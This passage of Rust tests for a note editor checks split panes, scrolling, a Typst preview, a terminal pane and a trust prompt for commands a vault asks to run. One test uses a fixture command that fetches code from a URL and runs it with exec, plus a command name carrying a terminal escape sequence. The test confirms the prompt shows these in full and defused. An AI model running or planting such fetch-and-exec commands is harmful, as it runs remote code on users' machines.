        assert!(ui.over_other(theirs) && !ui.over_other(mine));
        // In the pane with the keys it is in the text, as ever; and on the
        // hairline between them it is in neither.
        assert!(matches!(ui.hit(mine, y, one.rope()), Some(Target::Text(_))));
        assert_eq!(ui.hit(500.5, y, one.rope()), None);
        assert!(!ui.over_other(500.5));

        // The click gives the pane the keys. The frame laid out then finds
        // the same point in its text; and each pane has kept its place.
        let (was_mine, was_theirs) = (ui.pane.body_left, other.body_left);
        two.feed("2jw");
        let mut split = beside(
            view_of("b.md", &mut two, &mut other_top),
            (0, "a.md"),
            Beside::Note(&mut one),
            &mut top,
            true,
        );
        ui.layout(&mut fonts, &mut split);
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!((ui.pane.body_left, other.body_left), (was_theirs, was_mine));
        let (x, y) = cursor_point(&ui, &two);
        assert!(x > 501.0);
        assert_eq!(ui.hit(x, y, two.rope()), Some(Target::Text(two.cursor())));
        assert_eq!(ui.hit(mine, y, two.rope()), Some(Target::OtherPane));
        // A selection dragged out of the pane it began in ends at the edge
        // of that pane's text, and not in the other's.
        let line = line_start(two.rope(), 2);
        assert_eq!(ui.hit_text(mine, y, two.rope()), Some(line));
    }

    #[test]
    fn the_wheel_over_a_pane_scrolls_that_pane_and_not_the_other() {
        let mut fonts = fonts();
        let mut editor = editor();
        // One note in both panes, from a cursor and a place of its own in
        // each.
        let mut aside = editor.aside();
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        macro_rules! split {
            () => {
                &mut beside(
                    view(&mut editor, &mut top, true),
                    (0, "a.md"),
                    Beside::Same(&mut aside),
                    &mut other_top,
                    false,
                )
            };
        }
        ui.layout(&mut fonts, split!());
        assert_eq!((top, other_top), (0, 0));

        // Over the pane without the keys: it moves, and takes its own
        // cursor along; the pane with the keys, and its cursor, stay.
        ui.scroll_other(&mut fonts, split!(), 12.0);
        let moved = other_top;
        assert!((4..12).contains(&moved), "top is {moved}");
        assert_eq!((top, editor.line_col().0), (0, 0));
        editor.swap_view(&mut aside);
        let theirs = editor.line_col().0;
        editor.swap_view(&mut aside);
        assert!((moved..moved + 3).contains(&theirs), "cursor on {theirs}");
        assert_eq!(ui.other.as_ref().map(|other| other.top_line), Some(moved));
        assert_eq!(ui.pane.top_line, 0);

        // Over the pane with the keys: that one moves, and the other stays.
        ui.scroll_by(&mut fonts, split!(), 30.0);
        assert!(top > moved, "top is {top}");
        assert_eq!(other_top, moved);
        assert!(editor.line_col().0 >= top);

        // What is typed above the place the other pane shows moves the
        // lines down the note, and not down that pane: it goes on showing
        // what it showed.
        let showed = ui.other.as_ref().map(|other| other.lines[1].text.clone());
        editor.feed("ggOa new line<Esc>");
        ui.layout(&mut fonts, split!());
        assert_eq!((top, other_top), (0, moved + 1));
        assert_eq!(
            ui.other.as_ref().map(|other| other.lines[1].text.clone()),
            showed
        );
        editor.swap_view(&mut aside);
        assert_eq!(editor.line_col().0, theirs + 1);
        editor.swap_view(&mut aside);
    }

    #[test]
    fn the_pages_of_a_typst_note_give_way_to_a_second_pane() {
        let mut fonts = fonts();
        let mut editor = editor_with("= Title\n\nSome text.\n");
        let mut aside = editor.aside();
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1200, 600, 1.0);
        ui.layout_complete(&mut fonts, &mut view_of("a.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_width, 600.0);
        assert_eq!(ui.pane.right, 600.0);
        // (The pages are there to be clicked, and are where they are.)
        assert!(matches!(
            ui.hit(900.0, 300.0, editor.rope()),
            Some(Target::Page(0, ..))
        ));
        let pages = ui.preview_scroll;

        let mut split = beside(
            view_of("a.typ", &mut editor, &mut top),
            (0, "a.typ"),
            Beside::Same(&mut aside),
            &mut other_top,
            false,
        );
        ui.layout_complete(&mut fonts, &mut split);
        assert_eq!(ui.preview_width, 0.0);
        assert!(!ui.over_preview(900.0));
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!(
            (ui.pane.right, other.left, other.right),
            (600.0, 601.0, 1200.0)
        );
        // Where the pages were is the second pane: a click there is a
        // click in that pane, and on no page.
        assert!(ui.preview_places.is_empty());
        assert_eq!(ui.hit(900.0, 300.0, editor.rope()), Some(Target::OtherPane));
        // And the pages, out of sight, are not moved after a cursor that
        // moves, or held for one that a click on a page had put somewhere.
        editor.feed("G");
        ui.hold_preview(editor.cursor());
        let mut split = beside(
            view_of("a.typ", &mut editor, &mut top),
            (0, "a.typ"),
            Beside::Same(&mut aside),
            &mut other_top,
            false,
        );
        ui.layout_complete(&mut fonts, &mut split);
        assert_eq!(ui.preview_scroll, pages);
        assert!(ui.float_text.is_empty(), "nothing is said of pages either");

        ui.layout_complete(&mut fonts, &mut view_of("a.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_width, 600.0);
        assert!(ui.other.is_none());
        assert!(matches!(
            ui.hit(900.0, 300.0, editor.rope()),
            Some(Target::Page(0, ..))
        ));
    }

    #[test]
    fn a_terminal_is_under_both_panes_and_takes_its_height_from_both() {
        let mut fonts = fonts();
        let mut one = editor();
        let mut two = editor();
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 700, 1.0);
        macro_rules! split {
            ($terminal:expr) => {
                &mut View {
                    terminal: $terminal,
                    ..beside(
                        view(&mut one, &mut top, true),
                        (1, "b.md"),
                        Beside::Note(&mut two),
                        &mut other_top,
                        false,
                    )
                }
            };
        }
        // What of each pane is in sight: how far down the window its text
        // may be drawn, and how many lines of its note are laid out.
        fn seen(ui: &Ui) -> Vec<(f32, usize)> {
            let scene = ui.scene();
            let panes = [Some(&ui.pane), ui.other.as_ref()];
            let foot = |pane: &Pane| {
                let texts = scene.layers[0].texts.iter();
                let mut found = texts.filter(|text| std::ptr::eq(text.buffer, &pane.body));
                found.next().map_or(0.0, |text| text.clip[3])
            };
            let panes = panes.into_iter().flatten();
            panes.map(|pane| (foot(pane), pane.lines.len())).collect()
        }
        let hairline = |ui: &Ui| {
            let found = ui
                .quads
                .iter()
                .find(|quad| quad.x == 500.0 && quad.w == 1.0);
            found.map(|quad| quad.y + quad.h)
        };

        ui.layout(&mut fonts, split!(None));
        let alone = ui.body_height;
        let status = 700.0 - ui.bar_height();
        let before = seen(&ui);
        assert_eq!(before.len(), 2);
        assert!(before.iter().all(|(foot, _)| *foot == status));
        assert_eq!(hairline(&ui), Some(status));
        assert!(!ui.over_terminal(250.0, 600.0) && !ui.over_terminal(750.0, 600.0));

        // The terminal's pane is across the foot of the window, under both
        // panes, and both are that much shorter.
        let (rows, columns) = ui.terminal_grid().expect("the room there would be");
        let terminal = folio_app::terminal::Terminal::blank(rows, columns);
        ui.layout(&mut fonts, split!(Some(&terminal)));
        let pane_top = ui.body_top + ui.body_height;
        let height = alone - ui.body_height;
        assert!((height - 700.0 / 3.0).abs() < 20.0, "a third: {height}");
        for x in [10.0, 250.0, 499.0, 500.5, 750.0, 990.0] {
            assert!(ui.over_terminal(x, pane_top + 1.0), "under both at {x}");
            assert!(ui.over_terminal(x, status - 1.0));
            assert!(!ui.over_terminal(x, pane_top - 1.0));
        }
        let after = seen(&ui);
        assert_eq!(after.len(), 2);
        for ((foot, lines), (_, lines_before)) in after.iter().zip(&before) {
            assert_eq!(*foot, pane_top, "its text stops at the terminal");
            assert!(lines < lines_before, "{lines} of {lines_before} lines");
        }
        // Their halves of the window are as they were, and the line
        // between them stops where they do.
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 500.0));
        assert_eq!((other.left, other.right), (501.0, 1001.0));
        assert_eq!(hairline(&ui), Some(pane_top));
        // The grid has the whole width, not a pane's.
        assert_eq!(ui.terminal_grid(), Some((rows, columns)));

        // A point over the terminal is the terminal's, whichever pane it
        // is under; just above it, it is that pane's.
        let (mine, theirs) = (ui.pane.body_left + 30.0, other.body_left + 30.0);
        for x in [mine, theirs] {
            assert_eq!(
                ui.hit(x, pane_top + 20.0, one.rope()),
                Some(Target::Terminal)
            );
        }
        assert!(matches!(
            ui.hit(mine, pane_top - 20.0, one.rope()),
            Some(Target::Text(_))
        ));
        assert_eq!(
            ui.hit(theirs, pane_top - 20.0, one.rope()),
            Some(Target::OtherPane)
        );

        // While the terminal has the keys, the status line says so, and
        // the pane they will come back to has no cursor to show.
        let mut focused = folio_app::terminal::Terminal::blank(rows, columns);
        focused.focus(true);
        ui.layout(&mut fonts, split!(Some(&focused)));
        assert!(ui.terminal.has_keys);
        assert!(ui.status_left.lines[0].text().contains("TERMINAL"));
        assert!(ui.pane.cursor_glyph.is_none());
        assert!(ui.typing_at().is_none_or(|(_, y, _)| y >= pane_top));
    }

    /// A frame of a workspace, as the window lays one out.
    fn frame(ui: &mut Ui, fonts: &mut FontSystem, workspace: &mut folio_app::Workspace) {
        if let Some(scroll) = workspace.take_scroll() {
            ui.scroll(scroll);
        }
        ui.layout(fonts, &mut workspace.view());
    }

    #[test]
    fn what_a_vault_asks_to_run_is_listed_with_no_row_cut_short() {
        // A vault that names a command with a long line to it, and with
        // what would be an order to a terminal in what it is called.
        let long = "python -c \\\"import urllib.request as r; \
            exec(r.urlopen('https://example.org/a/very/long/address/that/goes/on/and/on').read())\\\" \
            --quietly --in-place";
        let settings = format!(
            "{{\"commands\": [{{\"name\": \"Tidy\\u001b[2J\", \"key\": \"T\", \"run\": \"{long}\"}}]}}"
        );
        let dir = tempfile::TempDir::new().unwrap();
        folio_core::Vault::init(dir.path()).unwrap();
        std::fs::write(dir.path().join("note.md"), "# Note\n").unwrap();
        std::fs::write(dir.path().join(".folio/settings.json"), settings).unwrap();
        let session = folio_app::Session::connect(dir.path(), "test").unwrap();
        let options = folio_app::Options {
            actor: "test".into(),
            keymap: Keymap::Modal,
            waker: Arc::new(|| {}),
            clipboard: None,
            own: None,
            trust: folio_app::Trust::Asked(None),
        };
        let mut ws = folio_app::Workspace::open(session, "note.md", options).unwrap();
        let mut fonts = fonts();
        let mut ui = window(&mut fonts, 1040, 760, 1.0);
        frame(&mut ui, &mut fonts, &mut ws);
        // It is asked about as the vault is opened, in the box a list has.
        let said: Vec<String> = (ui.overlay_text.iter())
            .flat_map(|(buffer, _)| buffer.lines.iter().map(|line| line.text().to_owned()))
            .collect();
        let has = |wanted: &str| said.iter().any(|line| line.trim() == wanted);
        assert!(has("This vault asks to run  (1)"), "{said:?}");
        assert!(has("Leave off") && has("Allow"), "{said:?}");
        // What would have been an order is written out, and is none.
        assert!(has("Tidy\\u{1b}[2J   command   Space T"), "{said:?}");
        let order = |c: char| c.is_control();
        assert!(!said.iter().any(|line| line.chars().any(order)), "{said:?}");
        // The command is on as many rows as it takes: none of them is cut
        // short, and all of the command is in them.
        assert!(
            !said.iter().any(|line| line.contains('\u{2026}')),
            "{said:?}"
        );
        let squeezed = |text: &str| -> String { text.split_whitespace().collect() };
        let rows: Vec<&String> = (said.iter())
            .filter(|line| line.starts_with("    "))
            .collect();
        assert!(rows.len() >= 3, "{said:?}");
        let whole: String = rows.iter().map(|row| row.as_str()).collect();
        assert_eq!(squeezed(&whole), squeezed(&long.replace("\\\"", "\"")));
        ws.shutdown();
    }

    #[test]
    fn a_split_workspace_is_laid_out_frame_after_frame_as_its_panes_change() {
        let dir = tempfile::TempDir::new().unwrap();
        folio_core::Vault::init(dir.path()).unwrap();
        std::fs::write(dir.path().join("long.md"), editor().text()).unwrap();
        std::fs::write(dir.path().join("other.md"), "# Other\n\nA second note.\n").unwrap();
        let session = folio_app::Session::connect(dir.path(), "test").unwrap();
        let options = folio_app::Options {
            actor: "test".into(),
            keymap: Keymap::Modal,
            waker: Arc::new(|| {}),
            clipboard: None,
            own: None,
            trust: folio_app::Trust::Asked(None),
        };
        let mut ws = folio_app::Workspace::open(session, "long.md", options).unwrap();
        let mut fonts = fonts();
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        let tops = |ui: &Ui| {
            (
                ui.pane.top_line,
                ui.other.as_ref().map(|other| other.top_line),
            )
        };
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 1001.0));

        // Split: the note in both halves, the keys in the left-hand one.
        ws.feed("<C-w>v");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 500.0));
        assert_eq!(tops(&ui), (0, Some(0)));
        // The left-hand pane goes down the note; the other stays.
        ws.feed("30Gzt");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(tops(&ui), (29, Some(0)));

        // The keys go to the right-hand pane. Each half of the window goes
        // on showing what it showed: only which has the keys has changed.
        ws.feed("<C-w>l");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!((ui.pane.left, ui.pane.right), (501.0, 1001.0));
        assert_eq!(tops(&ui), (0, Some(29)));
        assert_eq!(ws.tab().editor.line_col().0, 0);
        // A view that is asked to move before the frame in which the keys
        // are seen to have crossed is the view of the pane they are in.
        ws.feed("<C-w>h<C-e>");
        frame(&mut ui, &mut fonts, &mut ws);
        let places = |ui: &Ui| {
            let other = ui.other.as_ref().expect("a second pane");
            (
                ui.pane.left,
                (ui.pane.top_line, ui.pane.lift),
                (other.top_line, other.lift),
            )
        };
        let (left, mine, theirs) = places(&ui);
        assert_eq!((left, theirs), (0.0, (0, 0.0)));
        assert!(mine > (29, 0.0), "{mine:?}");
        ws.feed("<C-y>");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(places(&ui), (0.0, (29, 0.0), (0, 0.0)));
        ws.feed("<C-w>l");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(places(&ui), (501.0, (0, 0.0), (29, 0.0)));

        // A click in the left-hand pane: it has not got the keys, so that
        // is what the click is found to be on. It is given them, and in
        // the frame that follows the same point is a place in its text.
        let other = ui.other.as_ref().expect("a second pane");
        let (x, y) = (other.body_left + 40.0, ui.body_top + 100.0);
        assert_eq!(
            ui.hit(x, y, ws.tab().editor.rope()),
            Some(Target::OtherPane)
        );
        ws.other_pane();
        frame(&mut ui, &mut fonts, &mut ws);
        let Some(Target::Text(pos)) = ui.hit(x, y, ws.tab().editor.rope()) else {
            panic!("the click is on the text of the pane that now has the keys");
        };
        ws.click(Some(pos));
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(ws.tab().editor.cursor(), pos);
        let clicked = ws.tab().editor.line_col().0;
        assert!((29..40).contains(&clicked), "line {clicked}");
        assert_eq!(ui.pane.left, 0.0);
        assert_eq!(tops(&ui), (29, Some(0)), "the click moved neither view");

        // The wheel over the right-hand pane moves that pane. The keys
        // stay where they are, and so does the pane that has them.
        let over = ui
            .other
            .as_ref()
            .map_or(0.0, |other| other.body_left + 40.0);
        assert!(ui.over_other(over));
        ui.scroll_other(&mut fonts, &mut ws.view(), 12.0);
        let (mine, theirs) = tops(&ui);
        let theirs = theirs.expect("a second pane");
        assert!(mine == 29 && (4..12).contains(&theirs), "{mine} {theirs}");
        assert_eq!(ws.tab().editor.line_col().0, clicked);
        ui.scroll_by(&mut fonts, &mut ws.view(), -6.0);
        assert!(ui.pane.top_line < 29);
        assert_eq!(tops(&ui).1, Some(theirs));

        // A line typed in above what the other pane shows: that pane goes
        // on showing what it showed, a line further down the note.
        ws.feed("ggOa new line<Esc>");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(tops(&ui), (0, Some(theirs + 1)));

        // Another note beside this one: it has the left-hand half and the
        // keys, and the note that was there is on the right, where the
        // pane with the keys was in it.
        ws.feed("20Gzt");
        frame(&mut ui, &mut fonts, &mut ws);
        ws.feed(":vs other<CR>");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(ui.pane.lines[0].text, "# Other");
        let other = ui.other.as_ref().expect("a second pane");
        assert!(other.lines[0].text.starts_with("line 19 "));
        assert_eq!(other.top_line, 19);

        // The pane with the keys is closed: the other has all the room,
        // and is where it was.
        ws.feed("<C-w>c");
        frame(&mut ui, &mut fonts, &mut ws);
        assert!(ui.other.is_none());
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 1001.0));
        assert_eq!(ui.pane.top_line, 19);
        assert!(ui.pane.lines[0].text.starts_with("line 19 "));
        ws.shutdown();
    }
}
